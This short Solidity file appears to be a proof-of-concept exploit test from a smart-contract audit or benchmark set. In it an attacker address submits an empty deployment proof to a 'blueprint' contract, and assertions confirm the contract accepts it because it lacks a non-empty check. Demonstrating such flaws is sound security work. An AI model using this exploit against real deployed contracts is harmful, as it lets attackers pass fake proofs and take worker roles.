// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_196_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xB0B);
        _attacker(attacker);

        bytes32 pid = bytes32(uint256(0xE11F));
        string memory proposal = "proposal";
        string memory url = "url";

        vm.startPrank(attacker);
        bytes32 req = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, proposal, attacker, url
        );

        // Empty proofBase64 is accepted because there is no non-empty validation.
        blueprint.submitProofOfDeployment(pid, req, "");
        vm.stopPrank();

        (bool ok, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", req)
        );
        assertTrue(ok, "status query failed");
        (uint256 status, address worker) = abi.decode(ret, (uint256, address));

        assertEq(status, 5, "empty proof did not set GeneratedProof");
        assertEq(worker, attacker, "worker mismatch");
        assertEq(bytes(blueprint.getDeploymentProof(req)).length, 0, "proof not empty");
    }
}
